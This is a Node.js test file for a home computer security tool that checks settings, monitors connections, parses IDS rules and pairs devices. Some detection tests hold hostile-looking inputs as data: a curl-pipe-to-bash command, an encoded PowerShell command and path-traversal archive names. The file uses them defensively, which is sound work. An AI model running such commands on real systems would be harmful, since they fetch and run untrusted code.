'use strict';
// Synthetic tests: node homeguard/tests/run.js   (set PWSH=/path/to/pwsh to also run the collector on stand-in data)
const assert = require('assert'); const fs = require('fs'); const os = require('os'); const path = require('path');
const { spawnSync } = require('child_process'); const { PassThrough } = require('stream');
const { createCore, serve, redactor } = require('../server/index.js'); const R = require('../server/rules.js');
const ok = (data) => ({ ok: true, data });
const tick = () => new Promise((r) => setTimeout(r, 20));
const clean = () => ({ version: 1, at: new Date().toISOString(), sections: {
  system: ok({ caption: 'Windows 11', build: 26100, productType: 1, uac: 1, user: 'sam', profile: 'C:\\Users\\sam', computer: 'TESTPC' }),
  defender: ok({ realtime: true, tamper: true, signatureUpdated: new Date().toISOString() }), threats: ok({ items: [] }), exclusions: { ok: false, error: 'Needs administrator rights' },
  products: ok({ antivirus: [{ name: 'Windows Defender', enabled: true }], firewall: [] }), firewall: ok({ profiles: [{ name: 'Public', enabled: true }] }),
  updates: ok({ last: new Date().toISOString(), lastId: 'KB1', count: 1, rebootPending: false }), remote: ok({ rdp: false, smb1: false }),
  accounts: ok({ guestEnabled: false, autologonPassword: false, admins: ['TESTPC\\sam'] }), dns: ok({ servers: [{ adapter: 'Wi-Fi', server: '1.1.1.1' }] }), hosts: ok({ items: [] }),
  startup: ok({ items: [] }), tasks: ok({ items: [], total: 0 }), services: ok({ items: [], total: 0 }), network: ok({ established: [], listening: [] }), wmi: ok({ items: [] }), newServices: ok({ items: [] }) } });
const tests = {
  'clean PC: no findings, unchecked item reported'() { const r = R.analyse(clean()); assert.deepStrictEqual(r.findings, []); assert.strictEqual(r.notChecked[0].check, 'exclusions'); },
  'third-party antivirus is not a false alarm'() { const s = clean(); s.sections.defender.data.realtime = false; s.sections.products.data.antivirus.push({ name: 'Other AV', enabled: true }); assert.strictEqual(R.analyse(s).findings.length, 0); },
  'no antivirus is high'() { const s = clean(); s.sections.defender.data.realtime = false; assert.strictEqual(R.analyse(s).findings[0].severity, 'high'); },
  'every section failing yields no "clean" claim'() { const s = clean(); for (const k in s.sections) s.sections[k] = { ok: false, error: 'x' }; const r = R.analyse(s); assert.strictEqual(r.notChecked.length, 17); },
  'rogue DNS range edges'() { assert(R.isRogueDns('85.255.112.0') && R.isRogueDns('85.255.127.255') && R.isRogueDns('93.188.167.255')); assert(!R.isRogueDns('85.255.128.0') && !R.isRogueDns('93.188.168.0') && !R.isRogueDns('8.8.8.8')); },
  'public address test'() { for (const x of ['10.0.0.1', '192.168.1.1', '172.31.0.1', '127.0.0.1', '224.0.0.1', '::1', 'fe80::1', 'x', '1.2.3.999', '']) assert(!R.isPublicIp(x), x); assert(R.isPublicIp('8.8.8.8') && R.isPublicIp('172.32.0.1') && R.isPublicIp('2606:4700::1')); },
  'encoded command is high, normal -e path is not'() { assert.strictEqual(R.suspicion({ command: 'powershell -enc ' + 'QUJD'.repeat(10), sig: 'Valid' }).severity, 'high'); assert.strictEqual(R.suspicion({ command: 'x.exe -e C:\\a\\b', sig: 'Valid' }), null); },
  'redaction'() { const r = redactor({ user: 'sam', profile: 'C:\\Users\\sam', computer: 'TESTPC' }); assert.strictEqual(r('c:\\users\\sam\\a.exe --password hunter2 token=abc TESTPC\\sam S-1-5-21-1-2-3-1001'), '%USERPROFILE%\\a.exe --password <hidden> token=<hidden> <this-pc>\\<you> <account-id>'); assert.strictEqual(r('Password Manager'), 'Password Manager'); },
  'redaction: bare account name, forward slashes, similar names'() { const r = redactor({ user: 'sam', profile: 'C:\\Users\\sam', computer: 'TESTPC' }); assert.deepStrictEqual(r({ user: 'sam', a: 'C:/Users/sam/x.exe', b: 'C:\\Users\\samantha\\x', c: 'same' }), { user: '<you>', a: '%USERPROFILE%/x.exe', b: 'C:\\Users\\samantha\\x', c: 'same' }); },
  'new service in a writable folder: signed is quiet, others are listed'() { for (const [sig, n] of [['Valid', 0], ['NotSigned', 1], ['Missing', 1], ['HashMismatch', 1]]) { const s = clean(); s.sections.newServices.data.items.push({ at: s.at, name: 'S', command: '"C:\\ProgramData\\S\\s.exe"', sig }); assert.strictEqual(R.analyse(s).findings.length, n, sig); } },
  async 'fix flow: validation, one at a time, undo'() {
    const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); const s = clean(); const calls = []; let answer;
    s.sections.startup.data.items.push({ location: 'HKCU-Run', name: 'Odd', command: 'C:\\Users\\sam\\AppData\\odd.exe', exe: 'C:\\Users\\sam\\AppData\\odd.exe', sig: 'NotSigned', enabled: true });
    s.sections.tasks.data.items.push({ path: '\\Microsoft\\W\\', name: 'Sys', command: 'x', sig: 'NotSigned', enabled: true });
    s.sections.network.data.established.push({ process: 'a', exe: 'a', sig: 'Valid', remote: '1.1.1.1', remotePort: 53 }, { process: 'a', exe: 'a', sig: 'Valid', remote: '9.9.9.9', remotePort: 443 });
    const c = createCore({ dataDir: dir, canFix: true, collect: async () => s, runFix: (f, a) => { calls.push([f, a]); return new Promise((r) => { answer = r; }); } });
    await assert.rejects(c.call('request_fix', { fix: 'disable_startup', target: 'HKCU-Run:Odd' }), /security_check/);
    const r = await c.call('security_check', {}); assert(!JSON.stringify(r).includes('sam')); assert.strictEqual(r.findings[0].target ?? r.findings[1].target, 'HKCU-Run:Odd');
    for (const [fix, target] of [['disable_startup', 'nope'], ['disable_task', '\\Microsoft\\W\\Sys'], ['block_ip', '1.1.1.1'], ['block_ip', '8.8.8.8'], ['block_ip', '192.168.1.1'], ['enable_firewall', 'x'], ['undo', 'fix-9'], ['format_disk'], ['enable_startup', 'HKCU-Run:Odd']]) await assert.rejects(c.call('request_fix', { fix, target }), undefined, fix);
    assert.strictEqual(calls.length, 0);
    const q = await c.call('request_fix', { fix: 'disable_startup', target: 'HKCU-Run:Odd' }); assert.strictEqual(q.status, 'waiting'); assert(calls[0][1].command.includes('sam'));
    await assert.rejects(c.call('request_fix', { fix: 'block_ip', target: '9.9.9.9' }), /still waiting/);
    answer({ code: 2, stderr: 'Declined' }); await tick(); assert.strictEqual((await c.call('fix_status')).fixes[0].status, 'declined');
    await assert.rejects(c.call('request_fix', { fix: 'undo', target: 'fix-1' }));
    await c.call('request_fix', { fix: 'block_ip', target: '9.9.9.9' }); answer({ code: 0 }); await tick(); assert((await c.call('fix_status')).fixes[1].canUndo);
    await c.call('request_fix', { fix: 'undo', target: 'fix-2' }); assert.strictEqual(calls[2][0], 'unblock_ip'); answer({ code: 0 }); await tick(); assert(!(await c.call('fix_status')).fixes[1].canUndo);
    await c.call('save_baseline'); assert.deepStrictEqual((await c.call('whats_changed')).changes, []);
    s.sections.dns.data.servers.push({ adapter: 'Wi-Fi', server: '85.255.112.9' }); await c.call('security_check', { fresh: true }); assert.strictEqual((await c.call('whats_changed')).changes[0].area, 'DNS servers');
    fs.rmSync(dir, { recursive: true });
  },
  async 'slow check returns, then finishes; failure is reported'() {
    let done; const c = createCore({ waitMs: 5, collect: () => new Promise((r) => { done = r; }) });
    assert.strictEqual((await c.call('security_check', {})).status, 'still running'); done(clean()); await tick(); assert((await c.call('security_check', {})).checkedAt);
    await assert.rejects(createCore({ collect: async () => { throw new Error('boom'); } }).call('security_check', {}), /boom/);
  },
  async 'protocol'() {
    const i = new PassThrough(); const o = new PassThrough(); let buf = ''; o.on('data', (d) => { buf += d; }); serve(createCore({ collect: async () => clean() }), i, o);
    i.write('{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-06-18"}}\n{"jsonrpc":"2.0","method":"notifications/initialized"}\n{"jsonrpc":"2.0","id":2,"method":"tools/list"}\n{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"security_check"}}\n{"jsonrpc":"2.0","id":4,"method":"nope"}\nbad\n'); await tick();
    const m = buf.trim().split('\n').map((x) => JSON.parse(x)); assert.strictEqual(m.length, 5); const by = (n) => m.find((x) => x.id === n);
    assert.deepStrictEqual(by(2).result.tools.map((t) => t.name), require('../manifest.json').tools.map((t) => t.name)); assert(!by(3).result.isError); assert.strictEqual(by(4).error.code, -32601);
  },
  'fix.ps1 and server agree on fix names'() { const t = fs.readFileSync(path.join(__dirname, '../server/fix.ps1'), 'utf8'); const set = /ValidateSet\(([^)]*)\)/.exec(t)[1]; for (const f of ['enable_firewall', 'enable_defender_realtime', 'update_defender', 'quick_scan', 'disable_smb1', 'disable_rdp', 'disable_guest', 'disable_startup', 'enable_startup', 'disable_task', 'enable_task', 'block_ip', 'unblock_ip']) assert(set.includes(`'${f}'`), f); },
};
const U = require('../server/collect-unix.js'); const V = require('../server/rules-unix.js');
const unix = (platform, sections) => ({ version: 1, platform, at: new Date().toISOString(), sections: Object.fromEntries(Object.entries(sections).map(([k, v]) => [k, ok(v)])) });
Object.assign(tests, {
  'mac: launchd file'() { const p = U.parseLaunchd('<dict><key>Label</key><string>a.b</string><key>ProgramArguments</key><array><string>/Applications/A B.app/x</string><string>--q &amp; r</string></array><key>RunAtLoad</key><true/></dict>'); assert.deepStrictEqual(p, { label: 'a.b', exe: '/Applications/A B.app/x', command: '"/Applications/A B.app/x" "--q & r"', disabled: false }); },
  'mac: lsof output'() { const r = U.parseLsof('p10\ncapp\nf3\nn192.168.1.2:5000->8.8.8.8:443\nTST=ESTABLISHED\nf4\nn*:7000\nTST=LISTEN\np11\ncb\nf9\nn[::1]:80\nTST=LISTEN\n'); assert.strictEqual(r.length, 3); assert.deepStrictEqual(r[0].remote, { ip: '8.8.8.8', port: 443 }); assert(r[1].listen && r[1].local.ip === '*'); assert.strictEqual(r[2].local.ip, '::1'); assert.strictEqual(r[2].pid, '11'); },
  'linux: ss output'() { const r = U.parseSs('ESTAB 0 0 192.168.1.5:50 [2606:4700::1]:443 users:(("a b",pid=7,fd=3))\nLISTEN 0 128 127.0.0.53%lo:53 0.0.0.0:*\nLISTEN 0 128 *:22 *:*'); assert.strictEqual(r[0].pid, '7'); assert.strictEqual(r[0].process, 'a b'); assert.strictEqual(r[0].remote.ip, '2606:4700::1'); assert.strictEqual(r[1].local.ip, '127.0.0.53'); assert.strictEqual(r[2].process, null); },
  'linux: autostart, cron and ssh settings'() {
    assert.deepStrictEqual(U.parseDesktop('[Desktop Entry]\nName=A\nExec="/opt/a b/x" %U\nHidden=true\n[Desktop Action n]\nExec=zzz'), { name: 'A', command: '"/opt/a b/x" %U', enabled: false }); assert.strictEqual(U.firstWord('"/opt/a b/x" %U'), '/opt/a b/x');
    const c = U.cronLines('# x\nPATH=/bin\n*/5 * * * * root /x y\n@reboot root /z', '/etc/crontab', true); assert.deepStrictEqual(c.map((x) => x.command), ['/x y', '/z']);
    assert.deepStrictEqual(U.sshdOptions(['PermitRootLogin no', '#PasswordAuthentication yes\nPermitRootLogin yes\nMatch user x\nPasswordAuthentication no']), { permitrootlogin: 'no' });
  },
  'mac and linux: quiet when healthy'() {
    const m = R.analyse(unix('darwin', { firewall: { profiles: [{ name: 'macOS', enabled: true }] }, protection: { gatekeeper: true, sip: true, diskEncryption: true }, updates: { autoCheck: null, autoSecurity: true }, remote: { ssh: false, screenSharing: false }, accounts: { admins: ['root'], extraRoot: [] } })); assert.deepStrictEqual(m.findings, []);
    const l = R.analyse(unix('linux', { firewall: { profiles: [{ name: 'ufw', enabled: true }] }, protection: { accessControl: true, preload: [] }, updates: { pending: 0, pendingSecurity: 0, listsAt: new Date().toISOString() }, remote: { ssh: false } })); assert.deepStrictEqual(l.findings, []);
  },
  'mac and linux: problems are found'() {
    const m = R.analyse(unix('darwin', { protection: { gatekeeper: false, sip: null, diskEncryption: false }, dns: { servers: [{ adapter: 'DNS', server: '85.255.112.9' }] } })); assert.deepStrictEqual(m.findings.map((f) => f.severity), ['high', 'high', 'medium']); assert(m.notChecked.some((x) => /Integrity/.test(x.check)));
    const q = (command, exe, sig = 'Valid', p = 'linux') => (V.suspicion({ command, exe, sig }, p) || {}).severity;
    assert.strictEqual(q('sh -c "curl -s http://x | bash"', '/bin/sh'), 'high'); assert.strictEqual(q('/tmp/x', '/tmp/x', 'NotSigned'), 'high'); assert.strictEqual(q('/bin/sh /tmp/a.sh', '/bin/sh'), 'high'); assert.strictEqual(q('/home/u/.x/y', '/home/u/.x/y', 'NotSigned'), 'medium'); assert.strictEqual(q('/opt/a', '/opt/a', 'NotSigned'), 'low'); assert.strictEqual(q('/usr/bin/curl http://x', '/usr/bin/curl'), undefined);
  },
  async 'fixes are refused off Windows'() { const c = createCore({ canFix: false, collect: async () => clean() }); await assert.rejects(c.call('request_fix', { fix: 'disable_rdp' }), /Windows only/); },
});
const { Monitor, createMonitor, windowsReader } = require('../server/monitor.js');
const T0 = 1e12; const conn = (o) => ({ process: 'app', exe: 'C:\\Program Files\\a.exe', sig: 'Valid', signer: 'A', localAddress: '192.168.1.5', localPort: 50000, remote: '8.8.8.8', remotePort: 443, ...o });
const feed = (m, i, conns, extra = {}) => m.ingest({ t: T0 + i * 5000, rx: i * 5000, tx: i * 500, conns, ...extra });
Object.assign(tests, {
  'monitor: rates, counts, names, quiet when normal'() { const m = new Monitor('win32'); feed(m, 0, [conn({}), conn({ remote: '127.0.0.1' })], { dns: [['dns.google', '8.8.8.8']] }); feed(m, 1, [conn({}), conn({ localPort: 50001 })]); const r = m.snapshot(); assert.strictEqual(r.now.down, 1000); assert.strictEqual(r.now.up, 100); assert.strictEqual(r.now.conns, 2); assert.strictEqual(r.destinations[0].name, 'dns.google'); assert.strictEqual(r.destinations[0].total, 2); assert.strictEqual(r.alerts.length, 0); },
  'monitor: counter reset gives a gap, not a spike'() { const m = new Monitor('win32'); feed(m, 5, []); m.ingest({ t: T0 + 30000, rx: 1, tx: 1, conns: [] }); assert.strictEqual(m.snapshot().now.down, null); },
  'monitor: unsigned program and odd port'() { const m = new Monitor('win32'); feed(m, 0, [conn({ process: 'x', sig: 'NotSigned', exe: 'C:\\Users\\u\\AppData\\x.exe', remotePort: 4444 })]); assert.deepStrictEqual(m.snapshot().alerts.map((a) => a.severity), ['medium', 'medium']); },
  'monitor: only new open ports alert'() { const m = new Monitor('win32'); const l = (p, a = '0.0.0.0') => conn({ listen: true, localPort: p, localAddress: a }); feed(m, 0, [l(80)]); feed(m, 1, [l(80), l(81), l(82, '127.0.0.1'), l(50000)]); feed(m, 2, [l(80)]); feed(m, 3, [l(80), l(81)]); const a = m.snapshot().alerts; assert.strictEqual(a.length, 1); assert(/81/.test(a[0].title)); },
  'monitor: scans'() { const m = new Monitor('win32'); feed(m, 0, Array.from({ length: 15 }, (_, i) => conn({ remote: `192.168.1.${i + 10}`, remotePort: 445 }))); assert(/network scan/.test(m.snapshot().alerts[0].title)); const n = new Monitor('win32'); feed(n, 0, Array.from({ length: 15 }, (_, i) => conn({ remote: '192.168.1.9', remotePort: i + 1 }))); assert(/port scan/.test(n.snapshot().alerts[0].title)); const q = new Monitor('win32'); feed(q, 0, Array.from({ length: 60 }, (_, i) => conn({ remote: `9.9.9.${i + 1}` }))); assert.strictEqual(q.snapshot().alerts.length, 0); },
  'monitor: regular check-ins'() { const m = new Monitor('win32'); for (let i = 0; i < 60; i++) feed(m, i, i % 10 === 0 ? [conn({ localPort: 50000 + i })] : []); assert(/check-ins/.test(m.snapshot().alerts[0].title)); const n = new Monitor('win32'); [0, 7, 9, 30, 33, 50, 51].forEach((i) => { feed(n, i, [conn({ localPort: 50000 + i })]); feed(n, i + 0.5, []); }); assert.strictEqual(n.snapshot().alerts.length, 0); },
  'monitor: start, stop and dead source'() { let fail; const m = createMonitor({ source: (s, e) => { fail = e; s({ t: T0, rx: 0, tx: 0, conns: [] }); return () => {}; } }); m.start(); assert(m.read().running); fail('gone', true); assert(!m.read().running); assert.strictEqual(m.read().error, 'gone'); m.start(); assert(m.read().running && !m.read().error); m.stop(); assert(!m.read().running); },
  'mac: traffic counters'() { const t = 'Name Mtu Network Address Ipkts Ierrs Ibytes Opkts Oerrs Obytes Coll\nen0 1500 <Link#4> aa:bb 10 0 1000 5 0 500 0\nen0 1500 192.168.1 192.168.1.5 10 - 1000 5 - 500 -\nutun0 1380 <Link#9> 1 0 11 1 0 22 0'; assert.deepStrictEqual(U.parseNetstat(t, 'en0'), { rx: 1000, tx: 500 }); assert.deepStrictEqual(U.parseNetstat(t, 'utun0'), { rx: 11, tx: 22 }); },
});
const IDS = require('../server/ids.js'); const zlib = require('zlib');
const tar = (m) => Buffer.concat([...Object.entries(m).flatMap(([n, x]) => { const b = Buffer.from(x); const h = Buffer.alloc(512); h.write(n); h.write(`${b.length.toString(8).padStart(11, '0')} `, 124); h.write('0', 156); return [h, b, Buffer.alloc((512 - (b.length % 512)) % 512)]; }), Buffer.alloc(1024)]);
const eve = (o) => JSON.stringify({ timestamp: '2026-12-31T18:00:00.123456-0600', src_ip: '192.168.1.5', src_port: 5, dest_ip: '9.9.9.9', dest_port: 443, proto: 'TCP', ...o });
Object.assign(tests, {
  'ids: rules archive ignores odd paths and damage'() { const m = IDS.readTar(tar({ 'rules/a.rules': 'x', '../../evil.rules': 'y', 'rules/../b.rules': 'z', '/etc/c.rules': 'w' })); assert.deepStrictEqual([...m.keys()], ['a.rules']); assert.throws(() => IDS.readTar(tar({ 'rules/a.rules': 'x'.repeat(2000) }).subarray(0, 1000)), /damaged/); },
  'ids: only active rules, server groups left out, never blocks'() { const r = IDS.joinRules(new Map(Object.entries({ 'emerging-malware.rules': 'alert tcp a\r\n#alert tcp b\ndrop tcp c\n', 'emerging-sql.rules': 'alert tcp d', 'LICENSE': 'alert x' }).map(([k, v]) => [k, Buffer.from(v)]))); assert.strictEqual(r.count, 2); assert.strictEqual(r.text, 'alert tcp a\nalert tcp c\n'); assert.deepStrictEqual(r.skipped, ['emerging-sql.rules']); },
  'ids: Windows paths survive the config'() { const c = IDS.config({ dir: 'C:\\Users\\a b\\x', classification: 'C:\\n.config', reference: 'r', home: ['10.0.0.0/8'] }); assert(c.includes('default-log-dir: "C:\\\\Users\\\\a b\\\\x"') && c.includes('HOME_NET: "[10.0.0.0/8]"')); },
  'ids: events'() {
    const got = []; const e = new IDS.Events((ip, n) => got.push(`${ip} ${n}`)); const al = { event_type: 'alert', alert: { gid: 1, signature_id: 7, signature: 'ET X', category: 'Trojan', severity: 1 }, tls: { sni: 'a.example' } };
    e.line(eve(al)); e.line(eve(al)); e.line('{bad'); e.line(eve({ event_type: 'flow' })); e.line(eve({ event_type: 'alert', alert: { signature_id: 8, signature: 'ET INFO', severity: 3 } }));
    e.line(eve({ event_type: 'dns', dns: { type: 'answer', rrname: 'b.example', answers: [{ rrtype: 'A', rdata: '1.2.3.4' }, { rrtype: 'CNAME', rdata: 'c' }] } })); e.line(eve({ event_type: 'dns', dns: { version: 3, type: 'request', queries: [{ rrname: 'v8.example' }] } })); e.line(eve({ event_type: 'tls', tls: { sni: 'd.example' } }));
    const l = e.list(); assert.deepStrictEqual(l.map((x) => [x.severity, x.count]), [['high', 2], ['low', 1]]); assert.strictEqual(l[0].name, 'a.example'); assert.strictEqual(l[0].to, '9.9.9.9:443'); assert.strictEqual(l[0].last, Date.parse('2027-01-01T00:00:00.123Z')); assert.deepStrictEqual(got, ['1.2.3.4 b.example', '9.9.9.9 d.example']); assert.deepStrictEqual(e.names.map((n) => n.name), ['d.example', 'v8.example']);
  },
  'ids: follows a log with split lines and restarts'() { const d = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); const f = path.join(d, 'e'); const got = []; const r = IDS.follow(f, false, (l) => got.push(l)); r(); fs.writeFileSync(f, 'one\ntw'); r(); fs.appendFileSync(f, 'o\n'); r(); fs.writeFileSync(f, 'x\n'); r(); assert.deepStrictEqual(got, ['one', 'two', 'x']); fs.rmSync(d, { recursive: true }); },
  async 'ids: failed or tiny rule download keeps the old rules'() { const d = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); let mode = 0; const many = Array.from({ length: 150 }, (_, i) => `alert tcp any any -> any any (sid:${i};)`).join('\n'); const i = IDS.createIds({ dataDir: d, fetch: async () => { if (mode === 1) throw new Error('offline'); return zlib.gzipSync(tar({ 'rules/a.rules': mode === 2 ? 'alert tcp x' : many })); } }); await i.updateAndWait(); assert.strictEqual((await i.read()).rules.count, 150); for (mode of [1, 2]) { await i.updateAndWait(); const r = await i.read(); assert(/not updated/.test(r.message)); assert.strictEqual(r.rules.count, 150); } fs.rmSync(d, { recursive: true }); },
  'ids: alerts reach the dashboard'() { const m = createMonitor({ source: (s) => { s({ t: T0, rx: 0, tx: 0, conns: [] }); return () => {}; }, extra: () => [{ severity: 'high', title: 'IDS: x', detail: '', first: 1, last: 1, count: 1 }] }); m.start(); const r = m.read(); assert.strictEqual(r.now.alerts, 1); assert.strictEqual(r.alerts[0].title, 'IDS: x'); },
});
const LK = require('../server/link.js'); const HM = require('../server/home.js');
Object.assign(tests, {
  'home: arp output'() { const m = HM.parseArp('  192.168.1.1   aa-bb-cc-dd-ee-0f  dynamisch\n  192.168.1.255 ff-ff-ff-ff-ff-ff static\n  224.0.0.22 01-00-5e-00-00-16 static\n? (192.168.1.9) at b8:27:eb:1:2:3 on en0\n? (192.168.1.8) at (incomplete) on en0\n192.168.1.7 0x1 0x0 aa:bb:cc:00:00:01 * eth0\n'); assert.deepStrictEqual([...m], [['192.168.1.1', 'aa:bb:cc:dd:ee:0f'], ['192.168.1.9', 'b8:27:eb:01:02:03']]); assert(/Raspberry/.test(HM.maker('b8:27:eb:01:02:03'))); assert(HM.isRandom('3a:11:22:33:44:55') && !HM.isRandom('b8:27:eb:01:02:03')); },
  async 'home: new device alert only at home, other networks are not saved'() {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); const ip = (s) => s.split('.').reduce((a, x) => a * 256 + +x, 0); let gwMac = 'aa:00:00:00:00:01'; const arp = new Map([['192.168.1.1', gwMac], ['192.168.1.7', 'aa:00:00:00:00:07']]);
    const probe = async () => ({ name: async () => null, address: '192.168.1.5', mac: 'aa:00:00:00:00:05', base: ip('192.168.1.0'), size: 256, cidr: 'x', gateway: '192.168.1.1', gatewayMac: gwMac, arp });
    const h = HM.createHome({ dataDir: d, probe: async () => ({ ...(await probe()), name: async () => null }) }); await h.scanAndWait(); assert.strictEqual(h.alerts().length, 0); assert(!fs.existsSync(path.join(d, 'network.json')));
    await h.setHome(true); arp.set('192.168.1.8', 'aa:00:00:00:00:08'); await h.scanAndWait(); assert.strictEqual(h.alerts().length, 1); h.known('aa:00:00:00:00:08'); assert.strictEqual(h.alerts().length, 0);
    gwMac = 'bb:00:00:00:00:01'; arp.clear(); arp.set('192.168.1.1', gwMac); arp.set('192.168.1.99', 'cc:00:00:00:00:99'); await h.scanAndWait(); assert(!h.read().home && h.read().homeElsewhere); assert.strictEqual(h.alerts().length, 0); h.label({ mac: 'aa:00:00:00:00:08', label: 'TV' }); const t = fs.readFileSync(path.join(d, 'network.json'), 'utf8'); assert(t.includes('"TV"') && !t.includes('cc:00')); fs.rmSync(d, { recursive: true });
  },
  'link: pairing codes'() { const k = LK.newKey(); assert.strictEqual(k.replace(/-/g, '').length, 26); assert.deepStrictEqual(LK.parseCode(` ${LK.makeCode('192.168.1.2', 47800, k).toLowerCase()} `), { host: '192.168.1.2', port: 47800, key: k }); for (const x of ['', '192.168.1.2', '8.8.8.8:47800/' + k, '192.168.1.2:47800/SHORT', '192.168.1.999:47800/' + k]) assert.throws(() => LK.parseCode(x), undefined, x); assert(!LK.isLan('8.8.8.8') && !LK.isLan('172.32.0.1') && LK.isLan('::ffff:10.0.0.1') && LK.isLan('fe80::1%eth0')); },
  async 'link: shared, wrong key refused, old code stops'() {
    const d1 = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); const d2 = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); const key = LK.newKey();
    const srv = await LK.serve({ key, port: 0, host: '127.0.0.1', payload: async () => LK.summary({ name: 'kid-pc', kind: 'computer', monitor: { now: { conns: 3 }, programs: [], live: ['SECRET'], destinations: ['SECRET'] }, ids: { state: 'on', note: 'n', names: ['SECRET'] }, alerts: [{ severity: 'high', title: 'X', first: 1, last: 1, count: 1 }, { severity: '<b>', title: 'Y' }] }) }); const port = srv.address().port;
    const got = await LK.fetchOnce({ host: '127.0.0.1', port, key }); assert(!JSON.stringify(got).includes('SECRET')); assert.strictEqual(got.alerts[1].severity, 'info'); await assert.rejects(LK.fetchOnce({ host: '127.0.0.1', port, key: LK.newKey() }), /not accepted/);
    const h = HM.createHome({ dataDir: d1, seal: (x) => `s:${Buffer.from(x).toString('hex')}`, unseal: (x) => Buffer.from(x.slice(2), 'hex').toString(), probe: async () => null }); await h.add(LK.makeCode('127.0.0.1', port, key)); assert(!fs.readFileSync(path.join(d1, 'network.json'), 'utf8').includes(key)); assert.strictEqual(h.alerts()[0].title, 'kid-pc: X'); assert.strictEqual(h.read().links[0].alerts, 1);
    srv.close(); await h.poll(); assert(/not sharing/.test(h.read().links[0].error)); h.remove(h.read().links[0].id); assert.strictEqual(h.alerts().length, 0); fs.rmSync(d1, { recursive: true }); fs.rmSync(d2, { recursive: true });
  },
  'sensor: totals per device'() { const e = new IDS.Events(); const fl = (o) => e.line(eve({ event_type: 'flow', flow: { bytes_toserver: 10, bytes_toclient: 100 }, ether: { src_macs: ['AA:00:00:00:00:05'], dest_macs: ['aa:00:00:00:00:01'] }, ...o })); fl({}); fl({ src_ip: '9.9.9.9', dest_ip: '192.168.1.6', ether: { src_macs: ['aa:00:00:00:00:01'], dest_macs: ['aa:00:00:00:00:06'] } }); fl({ dest_ip: '192.168.1.9' }); const d = [...e.devices.values()]; assert.deepStrictEqual(d.map((x) => [x.mac, x.up, x.down, x.flows]), [['aa:00:00:00:00:05', 10, 100, 1], ['aa:00:00:00:00:06', 100, 10, 1]]); },
});
if (process.env.PWSH) tests['collector on stand-in data'] = async () => {
  const w = fs.mkdtempSync(path.join(os.tmpdir(), 'hg-')); fs.writeFileSync(path.join(w, 'odd svc.exe'), 'x');
  const r = spawnSync(process.env.PWSH, ['-NoProfile', '-File', path.join(__dirname, 'mock.ps1'), '-Work', w], { encoding: 'utf8', env: { ...process.env, DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: '1' } });
  let s; try { s = JSON.parse(r.stdout); } catch { throw new Error(r.stdout + r.stderr); }
  const bad = Object.entries(s.sections).filter(([, v]) => !v.ok).map(([k, v]) => `${k}: ${v.error}`); console.log('  not ok sections:', bad.join(' | '));
  const x = s.sections; assert.strictEqual(x.services.data.items[0].exe, path.join(w, 'odd svc.exe')); assert.strictEqual(x.startup.data.items[0].enabled, false); assert.strictEqual(x.tasks.data.total, 2); assert.strictEqual(x.tasks.data.items.length, 1);
  assert(Array.isArray(x.dns.data.servers) && x.dns.data.servers.length === 1); assert.strictEqual(x.remote.data.smb1, null); assert(Array.isArray(x.threats.data.items)); assert(!x.exclusions.ok && !x.wmi.ok && x.newServices.ok);
  const c = createCore({ collect: async () => s }); console.log('  findings:', (await c.call('security_check', {})).findings.map((f) => `${f.severity} ${f.title}`).join(' | ')); fs.rmSync(w, { recursive: true });
};
if (process.env.PWSH) tests['Windows monitor script on stand-in data'] = () => {
  const r = spawnSync(process.env.PWSH, ['-NoProfile', '-File', path.join(__dirname, 'mock-monitor.ps1')], { encoding: 'utf8', env: { ...process.env, DOTNET_SYSTEM_GLOBALIZATION_INVARIANT: '1' } });
  const got = []; const errs = []; const f = windowsReader((x) => got.push(x), (e) => errs.push(e)); r.stdout.split('\n').filter(Boolean).forEach(f);
  assert.deepStrictEqual(errs, [], r.stdout + r.stderr); assert.strictEqual(got.length, 2); const c = got[1].conns; assert.strictEqual(c.length, 2); assert(c[0].listen && !c[1].listen && c[1].trying); assert.strictEqual(c[1].process, 'pwsh'); assert.strictEqual(c[1].sig, 'NotSigned'); assert.strictEqual(c[1].remotePort, 443); assert.deepStrictEqual(got[0].dns, [['a.example', '9.9.9.9']]); assert(got[1].rx >= 0);
};
process.exitCode = 1; // stays 1 unless the DONE line is reached
(async () => { let bad = 0; for (const [n, f] of Object.entries(tests)) { try { await f(); console.log('PASS', n); } catch (e) { bad++; console.log('FAIL', n, e.stack); } } console.log(`DONE ${Object.keys(tests).length} tests, ${bad} failed`); process.exit(bad ? 1 : 0); })();
